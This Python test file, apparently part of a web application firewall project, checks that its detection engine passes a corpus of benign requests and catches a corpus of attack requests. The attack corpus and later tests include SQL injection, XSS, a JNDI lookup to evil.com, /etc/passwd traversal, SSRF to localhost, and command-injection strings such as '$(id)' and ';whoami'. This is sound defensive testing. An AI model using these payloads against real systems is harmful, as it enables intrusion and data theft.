import json
import pathlib
import sys
import time
import unittest
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch

try:
    from test_security_regressions import _install_missing_dependency_stubs
except ImportError:
    from backend.tests.test_security_regressions import _install_missing_dependency_stubs

_install_missing_dependency_stubs()

BACKEND_ROOT = pathlib.Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.engine.detector import DetectionEngine, HttpLogInput, invalidate_rules_cache  # noqa: E402


def _rules_for_corpus() -> dict[str, SimpleNamespace]:
    return {
        "RULE-SQLI-01": SimpleNamespace(
            id="RULE-SQLI-01",
            name="SQL Injection",
            attack_type="SQLi",
            threshold_value=1,
            window_seconds=1,
            severity="Critical",
            enabled=True,
            auto_block=True,
            block_ttl_minutes=60,
            mode="enforce",
            anomaly_threshold=5,
        ),
        "RULE-XSS-01": SimpleNamespace(
            id="RULE-XSS-01",
            name="XSS",
            attack_type="XSS",
            threshold_value=1,
            window_seconds=1,
            severity="High",
            enabled=True,
            auto_block=True,
            block_ttl_minutes=30,
            mode="enforce",
            anomaly_threshold=5,
        ),
        "RULE-CMDI-01": SimpleNamespace(
            id="RULE-CMDI-01",
            name="OS Command Injection",
            attack_type="CMDi",
            threshold_value=1,
            window_seconds=1,
            severity="Critical",
            enabled=True,
            auto_block=True,
            block_ttl_minutes=60,
            mode="enforce",
            anomaly_threshold=5,
        ),
        "RULE-TRAV-01": SimpleNamespace(
            id="RULE-TRAV-01",
            name="Path Traversal",
            attack_type="Path Traversal",
            threshold_value=1,
            window_seconds=1,
            severity="High",
            enabled=True,
            auto_block=True,
            block_ttl_minutes=60,
            mode="enforce",
            anomaly_threshold=5,
        ),
        "RULE-SSRF-01": SimpleNamespace(
            id="RULE-SSRF-01",
            name="SSRF",
            attack_type="SSRF",
            threshold_value=1,
            window_seconds=1,
            severity="High",
            enabled=True,
            auto_block=True,
            block_ttl_minutes=60,
            mode="enforce",
            anomaly_threshold=5,
        ),
        "RULE-NOSQLI-01": SimpleNamespace(
            id="RULE-NOSQLI-01",
            name="NoSQL Injection",
            attack_type="NoSQLi",
            threshold_value=1,
            window_seconds=1,
            severity="High",
            enabled=True,
            auto_block=False,
            block_request=False,
            block_ttl_minutes=60,
            mode="detect_only",
            anomaly_threshold=5,
        ),
        "RULE-SSTI-01": SimpleNamespace(
            id="RULE-SSTI-01",
            name="Server-Side Template Injection",
            attack_type="SSTI",
            threshold_value=1,
            window_seconds=1,
            severity="Critical",
            enabled=True,
            auto_block=False,
            block_request=False,
            block_ttl_minutes=60,
            mode="detect_only",
            anomaly_threshold=5,
        ),
    }


LEGITIMATE_CORPUS: list[tuple[str, str, str]] = [
    # 12 mẫu bắt buộc từ đặc tả
    ("POST", "/api/v1/reviews", '{"comment":"Great product -- would buy again"}'),
    ("POST", "/api/v1/courses", '{"title":"Learn JavaScript: the basics"}'),
    ("POST", "/api/v1/profile", '{"bio":"I love css /* comments */ in code"}'),
    ("GET", "/api/v1/search?q=how+to+use+../docs+folder", ""),
    ("POST", "/api/v1/orders", '{"note":"Hello; id like to order"}'),
    ("GET", "/api/v1/search?q=select+union+of+two+sets", ""),
    ("POST", "/api/v1/messages", '{"text":"Visit http://localhost:3000/docs for help"}'),
    ("GET", "/api/v1/users?name=O'Brien", ""),
    ("POST", "/api/v1/messages", '{"msg":"Rock && roll"}'),
    ("GET", "/api/v1/search?search=C%2B%2B+vs+C%23", ""),
    ("GET", "/api/v1/contacts?phone=%2B84+90+123+4567", ""),
    ("GET", "/api/v1/search?q=drop+table+of+contents", ""),
    # 22+ mẫu hợp lệ bổ sung (tiếng Việt, JSON lồng nhau, markdown, URL gạch nối, blog SQL/dev)
    ("POST", "/api/v1/posts", '{"title":"Bảo mật ứng dụng web với FastAPI và PostgreSQL","lang":"vi"}'),
    ("POST", "/api/v1/posts", '{"markdown":"# Hướng dẫn\\n- Bước 1: Tạo khóa bí mật\\n- Bước 2: Bật 2FA -- hoàn tất"}'),
    ("GET", "/api/v1/articles/security-best-practices-2026-part-1?ref=home-feed", ""),
    ("POST", "/api/v1/blog", '{"body":"Trong SQL, mệnh đề SELECT và UNION cần được viết qua tham số ràng buộc để an toàn."}'),
    ("POST", "/api/v1/orders/nested", '{"customer":{"name":"Trần Thị Bích Ngọc","address":{"city":"Hà Nội","note":"Giao trước 17h"}},"items":[{"sku":"LAP-01","qty":1}]}'),
    ("GET", "/api/v1/docs/getting-started-with-docker-compose?tab=env-vars", ""),
    ("POST", "/api/v1/comments", '{"content":"Bài viết rất hay! Xem thêm tại https://docs.example.org/app-sec-guide"}'),
    ("POST", "/api/v1/snippets", '{"language":"css","code":".card { color: #1e293b; /* màu nền tối */ }"}'),
    ("GET", "/api/v1/search?q=l%E1%BB%97+h%E1%BB%95ng+b%E1%BA%A3o+m%E1%BA%ADt+web&page=3", ""),
    ("POST", "/api/v1/feedback", '{"rating":5,"tags":["nhanh","on-dinh"],"message":"Không gặp lỗi 403 nhầm lẫn."}'),
    ("GET", "/api/v1/catalog?category=phu-kien-may-tinh&price_range=100000-500000", ""),
    ("POST", "/api/v1/tickets", '{"subject":"Yêu cầu hỗ trợ cài đặt VPN nội bộ","priority":"medium"}'),
    ("POST", "/api/v1/math", '{"expression":"(a + b) * (c - d) / 2 = 100","unit":"cm"}'),
    ("GET", "/api/v1/users/nguyen-van-a/activity?from=2026-01-01&to=2026-03-31", ""),
    ("POST", "/api/v1/settings", '{"display":"24h","unionName":"Công đoàn Khối Kỹ thuật","dropOldDrafts":false}'),
    ("POST", "/api/v1/notes", '{"content":"Dùng lệnh grep hoặc sed trên Linux để lọc log; sau đó tổng hợp báo cáo."}'),
    ("GET", "/api/v1/products/usb-c-hub-7-in-1?utm_source=newsletter-march", ""),
    ("POST", "/api/v1/code-review", '{"comment":"Nên tách hàm validate_ip() và thêm docstring cho rõ ràng -- cảm ơn bạn!"}'),
    ("GET", "/api/v1/help?topic=javascript-async-await-explained", ""),
    ("POST", "/api/v1/webhooks/notify", '{"event":"invoice.paid","url":"https://billing.partner.example.com/hook"}'),
    ("GET", "/api/v1/reports?title=Tong+hop+quy+1+--+2026", ""),
    ("POST", "/api/v1/translations", '{"vi":"Xin chào; tôi muốn đặt hàng ngay hôm nay","en":"Hello; I would like to place an order"}'),
]

ATTACK_CORPUS: list[tuple[str, str, str]] = [
    ("GET", "/api/v1/items?id=1+OR+1%3D1", ""),
    ("GET", "/api/v1/items?id=1+AND+1%3D1", ""),
    ("GET", "/api/v1/users?name=%27+OR+%27a%27%3D%27a", ""),
    ("GET", "/api/v1/items?id=1;SELECT+pg_sleep(5)", ""),
    ("GET", "/api/v1/items?id=1+UNION/**/SELECT+1,2", ""),
    ("GET", "/api/v1/items?id=1/*!50000UNION*/+SELECT+1", ""),
    ("GET", "/api/v1/items?id=1+AND+extractvalue(1,concat(0x7e,version()))", ""),
    ("GET", "/api/v1/items?id=1+AND+(SELECT+COUNT(*)+FROM+information_schema.tables)>0", ""),
    ("POST", "/api/v1/search", '{"q":"\\u0027 OR 1=1"}'),
    ("POST", "/api/v1/comments", '{"c":"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e"}'),
    ("POST", "/api/v1/comments", "<img src=x onerror=alert(1)>"),
    ("POST", "/api/v1/comments", "<svg onpointerenter=alert(1)>"),
    ("POST", "/api/v1/comments", "<body onpageshow=alert(1)>"),
    ("POST", "/api/v1/comments", "<details open ontoggle=alert(1)>"),
    ("POST", "/api/v1/comments", "<iframe srcdoc='<script>alert(1)</script>'>"),
    ("GET", "/api/v1/preview?x=data:text/html;base64,PHNjcmlwdD4=", ""),
    ("POST", "/api/v1/logs", "${jndi:ldap://evil.com/a}"),
    ("GET", "/api/v1/files?file=....//....//etc/passwd", ""),
    ("GET", "/api/v1/files?file=..%252f..%252fetc/passwd", ""),
    ("GET", "/api/v1/fetch?u=http://2130706433/", ""),
    ("GET", "/api/v1/fetch?u=http://[::ffff:127.0.0.1]/", ""),
    ("GET", "/api/v1/run?cmd=$(id)", ""),
    ("GET", "/api/v1/run?x=a|id", ""),
    ("GET", "/api/v1/run?x=a%0aid", ""),
]


class DetectorCorpusTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        invalidate_rules_cache()
        self.rules = _rules_for_corpus()
        self.engine = DetectionEngine(MagicMock())

        async def _fake_load_rules(_db):
            return self.rules

        self.engine._load_rules = _fake_load_rules  # type: ignore[method-assign]
        self.db = MagicMock()
        self.db.add = MagicMock()
        self.db.commit = AsyncMock()

    async def test_corpus_zero_false_positives_and_full_attack_recall(self):
        self.assertGreaterEqual(len(LEGITIMATE_CORPUS), 32)
        false_positives = []
        for method, endpoint, payload in LEGITIMATE_CORPUS:
            res = await self.engine.inspect_signatures(
                self.db,
                HttpLogInput(source_ip="198.51.100.30", method=method, endpoint=endpoint, payload=payload),
            )
            if res is not None:
                false_positives.append((endpoint, payload, res.attack_type, res.matched_pattern))
        self.assertEqual(false_positives, [], f"False positives found: {false_positives}")

        false_negatives = []
        for method, endpoint, payload in ATTACK_CORPUS:
            res = await self.engine.inspect_signatures(
                self.db,
                HttpLogInput(source_ip="198.51.100.31", method=method, endpoint=endpoint, payload=payload),
            )
            if res is None:
                false_negatives.append((method, endpoint, payload))
        self.assertEqual(false_negatives, [], f"Missed attacks in corpus: {false_negatives}")

    async def test_padding_bypass_headers_and_256kb_performance(self):
        # 1. Payload sau > 3000 ký tự đệm vẫn bị bắt (không còn cắt body[:2048])
        padded_body = ("A" * 3500) + " ' UNION SELECT username, password FROM users--"
        res_pad = await self.engine.inspect_signatures(
            self.db,
            HttpLogInput(source_ip="198.51.100.32", method="POST", endpoint="/api/v1/search", payload=padded_body),
        )
        self.assertIsNotNone(res_pad)
        assert res_pad is not None
        self.assertEqual(res_pad.attack_type, "SQLi")

        # 2. Quét header User-Agent / Referer / X-Forwarded-Host
        res_hdr = await self.engine.inspect_signatures(
            self.db,
            HttpLogInput(
                source_ip="198.51.100.33",
                method="GET",
                endpoint="/api/v1/products",
                payload="",
                headers={"User-Agent": "Mozilla/5.0; id", "Referer": "https://evil.test/?q=<script>alert(1)</script>"},
            ),
        )
        self.assertIsNotNone(res_hdr)

        # 3. Kiểm tra trực tiếp qua HttpSecurityCollectorMiddleware với body > 3000 bytes
        from unittest.mock import patch
        from app.middleware.http_collector import HttpSecurityCollectorMiddleware

        async def _ok_app(_scope, _receive, send):
            await send({"type": "http.response.start", "status": 200, "headers": []})
            await send({"type": "http.response.body", "body": b'{"ok":true}', "more_body": False})

        redis_mw = MagicMock()
        redis_mw.exists = AsyncMock(return_value=0)
        redis_mw.publish = AsyncMock()
        mw = HttpSecurityCollectorMiddleware(app=_ok_app, redis_client=redis_mw)
        db_ctx = MagicMock()
        db_ctx.__aenter__ = AsyncMock(return_value=self.db)
        db_ctx.__aexit__ = AsyncMock(return_value=False)
        sent = []
        chunks = [padded_body.encode("utf-8")]

        async def _recv():
            if chunks:
                return {"type": "http.request", "body": chunks.pop(0), "more_body": False}
            return {"type": "http.request", "body": b"", "more_body": False}

        async def _send(msg):
            sent.append(msg)

        with (
            patch("app.middleware.http_collector.AsyncSessionLocal", return_value=db_ctx),
            patch("app.middleware.http_collector.FirewallEnforcer.is_whitelisted", AsyncMock(return_value=False)),
            patch("app.middleware.http_collector.FirewallEnforcer.block_ip", AsyncMock(return_value=(True, None, "nginx_conf_synced"))),
            patch("app.middleware.http_collector.DetectionEngine.update_event_block_status", AsyncMock()),
            patch("app.middleware.http_collector.DetectionEngine._load_rules", AsyncMock(return_value=self.rules)),
        ):
            await mw(
                {
                    "type": "http",
                    "method": "POST",
                    "path": "/api/v1/search",
                    "query_string": b"",
                    "scheme": "http",
                    "client": ("198.51.100.35", 12345),
                    "headers": [(b"content-length", str(len(padded_body)).encode("ascii"))],
                },
                _recv,
                _send,
            )
        self.assertEqual(sent[0]["status"], 403)

        # 4. Hiệu năng regex trên đầu vào 256KB (< 50ms)
        large_clean_body = '{"data":"' + ("x" * (256 * 1024 - 16)) + '"}'
        t0 = time.perf_counter()
        res_perf = await self.engine.inspect_signatures(
            self.db,
            HttpLogInput(source_ip="198.51.100.34", method="POST", endpoint="/api/v1/bulk", payload=large_clean_body),
        )
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        self.assertIsNone(res_perf)
        self.assertLess(elapsed_ms, 50.0, f"256KB scan too slow: {elapsed_ms:.2f}ms")

    async def test_holdout_quality_gate_zero_fp_and_zero_fn(self):
        holdout_dir = pathlib.Path(__file__).resolve().parent / "holdout"
        benign_cases = json.loads((holdout_dir / "benign.json").read_text(encoding="utf-8"))
        attack_cases = json.loads((holdout_dir / "attacks.json").read_text(encoding="utf-8"))

        self.assertGreaterEqual(len(benign_cases), 39)
        self.assertGreaterEqual(len(attack_cases), 38)

        false_positives = []
        for item in benign_cases:
            res = await self.engine.inspect_signatures(
                self.db,
                HttpLogInput(
                    source_ip="198.51.100.40",
                    method=item["method"],
                    endpoint=item["endpoint"],
                    payload=item["payload"],
                ),
            )
            if res is not None:
                false_positives.append((item, res.attack_type, res.matched_pattern, res.score))
        self.assertEqual(false_positives, [], f"Holdout benign FP (>0): {false_positives}")

        false_negatives = []
        for item in attack_cases:
            res = await self.engine.inspect_signatures(
                self.db,
                HttpLogInput(
                    source_ip="198.51.100.41",
                    method=item["method"],
                    endpoint=item["endpoint"],
                    payload=item["payload"],
                ),
            )
            if res is None:
                false_negatives.append(item)
        self.assertEqual(false_negatives, [], f"Holdout attack FN (>0): {false_negatives}")

    async def test_deeply_nested_json_no_recursion_error_and_waf_error_fallback(self):
        from app.core.config import settings
        from app.middleware.http_collector import _WAF_ERROR_EVENT_LAST, HttpSecurityCollectorMiddleware

        for depth in (1000, 5000, 20000):
            nested = ("[" * depth) + '"ok"' + ("]" * depth)
            self.db.add.reset_mock()
            t0 = time.perf_counter()
            res = await self.engine.inspect_signatures(
                self.db,
                HttpLogInput(source_ip="198.51.100.42", method="POST", endpoint="/api/v1/json", payload=nested),
            )
            elapsed_ms = (time.perf_counter() - t0) * 1000.0
            self.assertLess(elapsed_ms, 100.0, f"Depth {depth} JSON took {elapsed_ms:.2f}ms")
            self.assertIsNotNone(res)
            assert res is not None
            self.assertIn("Deeply Nested JSON", res.matched_pattern)
            self.db.add.assert_called_once()

        # Kiểm tra middleware bọc lỗi engine: không văng 500, ghi sự kiện WAF-ERROR và tôn trọng fail_closed_on_waf_error
        async def _ok_app(_scope, _receive, send):
            await send({"type": "http.response.start", "status": 200, "headers": []})
            await send({"type": "http.response.body", "body": b'{"ok":true}', "more_body": False})

        redis_mw = MagicMock()
        redis_mw.exists = AsyncMock(return_value=0)
        redis_mw.publish = AsyncMock()
        mw = HttpSecurityCollectorMiddleware(app=_ok_app, redis_client=redis_mw)
        db_ctx = MagicMock()
        db_ctx.__aenter__ = AsyncMock(return_value=self.db)
        db_ctx.__aexit__ = AsyncMock(return_value=False)

        async def _empty_recv():
            return {"type": "http.request", "body": b"", "more_body": False}

        old_fail_closed = settings.fail_closed_on_waf_error
        try:
            _WAF_ERROR_EVENT_LAST.clear()
            settings.fail_closed_on_waf_error = False
            sent_open = []
            self.db.add.reset_mock()
            with (
                patch("app.middleware.http_collector.AsyncSessionLocal", return_value=db_ctx),
                patch("app.middleware.http_collector.FirewallEnforcer.is_whitelisted", AsyncMock(return_value=False)),
                patch("app.middleware.http_collector.DetectionEngine.inspect_signatures", AsyncMock(side_effect=RuntimeError("boom"))),
                patch("app.middleware.http_collector.DetectionEngine.inspect_rate_rules", AsyncMock(return_value=None)),
            ):
                await mw(
                    {
                        "type": "http",
                        "method": "GET",
                        "path": "/api/v1/test-open",
                        "query_string": b"",
                        "scheme": "http",
                        "client": ("198.51.100.43", 1000),
                        "headers": [],
                    },
                    _empty_recv,
                    lambda m: sent_open.append(m) or AsyncMock()(),
                )
            self.assertEqual(sent_open[0]["status"], 200)
            self.db.add.assert_called_once()
            self.assertEqual(self.db.add.call_args.args[0].attack_type, "WAF-ERROR")

            _WAF_ERROR_EVENT_LAST.clear()
            settings.fail_closed_on_waf_error = True
            sent_closed = []
            with (
                patch("app.middleware.http_collector.AsyncSessionLocal", return_value=db_ctx),
                patch("app.middleware.http_collector.FirewallEnforcer.is_whitelisted", AsyncMock(return_value=False)),
                patch("app.middleware.http_collector.DetectionEngine.inspect_signatures", AsyncMock(side_effect=RuntimeError("boom"))),
            ):
                await mw(
                    {
                        "type": "http",
                        "method": "GET",
                        "path": "/api/v1/test-closed",
                        "query_string": b"",
                        "scheme": "http",
                        "client": ("198.51.100.44", 1001),
                        "headers": [],
                    },
                    _empty_recv,
                    lambda m: sent_closed.append(m) or AsyncMock()(),
                )
            self.assertEqual(sent_closed[0]["status"], 403)
        finally:
            settings.fail_closed_on_waf_error = old_fail_closed

    async def test_null_byte_in_json_does_not_bypass_kv_extraction(self) -> None:
        res = await self.engine.inspect_signatures(
            self.db,
            HttpLogInput(
                source_ip="198.51.100.77",
                method="POST",
                endpoint="/api/v1/exec",
                payload='{"cmd":"ping 1.1.1.1\x00;whoami"}',
            ),
        )
        self.assertIsNotNone(res)
        assert res is not None
        self.assertEqual(res.attack_type, "CMDi")


if __name__ == "__main__":
    unittest.main()
